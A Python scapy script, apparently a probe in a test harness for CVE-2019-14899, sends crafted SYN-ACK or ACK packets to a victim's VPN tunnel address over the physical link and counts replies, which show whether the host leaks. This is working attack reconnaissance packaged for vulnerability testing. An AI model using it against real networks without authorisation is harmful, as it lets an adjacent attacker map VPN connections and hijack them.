#!/usr/bin/env python3
"""Packet probe for the CVE-2019-14899 test.

Models the adjacent (on-link) attacker from Tolley et al., "Blind In/On-Path
Attacks and Applications to VPNs": send a TCP packet addressed to the victim's
*tunnel* IP but delivered over the victim's *physical* link, then listen for a
cleartext reply. A reply (RST or challenge-ACK) means the victim's stack accepted
a packet for its tunnel address arriving outside the tunnel — the leak the CVE
exploits to infer the virtual IP, then live connections, then sequence numbers.

Prints RESPONSES=<n> and exits 0; the caller decides pass/fail.

Usage: cve_probe.py <iface> <target_ip> <mode> [sport] [dport]
  mode synack : SYN-ACK to a (likely) closed port -> a vulnerable host sends RST
  mode ack    : bare ACK matching a guessed 4-tuple -> a vulnerable host sends a
                challenge-ACK when the connection exists (CVE step 2/3)
"""
import sys
import time

from scapy.all import IP, TCP, AsyncSniffer, conf, send

SRC = "192.0.2.2"  # the attacker's own address on the victim's link


def main() -> int:
    iface, target, mode = sys.argv[1], sys.argv[2], sys.argv[3]
    sport = int(sys.argv[4]) if len(sys.argv) > 4 else 443
    dport = int(sys.argv[5]) if len(sys.argv) > 5 else 54321

    conf.iface = iface
    conf.verb = 0

    # Only count packets *from* the probed address: those are the victim's replies.
    sniffer = AsyncSniffer(iface=iface, filter=f"tcp and src host {target}")
    sniffer.start()
    time.sleep(0.5)

    if mode == "synack":
        # Unsolicited SYN-ACK: RFC 793 says respond RST if no such connection.
        pkt = IP(src=SRC, dst=target) / TCP(sport=sport, dport=dport, flags="SA", seq=12345)
    elif mode == "ack":
        # Bare ACK: elicits a challenge-ACK (RFC 5961) if the 4-tuple is live.
        pkt = IP(src=SRC, dst=target) / TCP(sport=sport, dport=dport, flags="A", seq=12345, ack=1)
    else:
        print(f"unknown mode {mode}", file=sys.stderr)
        return 2

    for _ in range(5):
        send(pkt)
        time.sleep(0.1)

    time.sleep(1.5)
    pkts = sniffer.stop() or []

    print(f"RESPONSES={len(pkts)}")
    for p in pkts[:5]:
        if TCP in p:
            print(f"  reply: {p[IP].src}:{p[TCP].sport} -> {p[IP].dst}:{p[TCP].dport} "
                  f"flags={p[TCP].flags}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
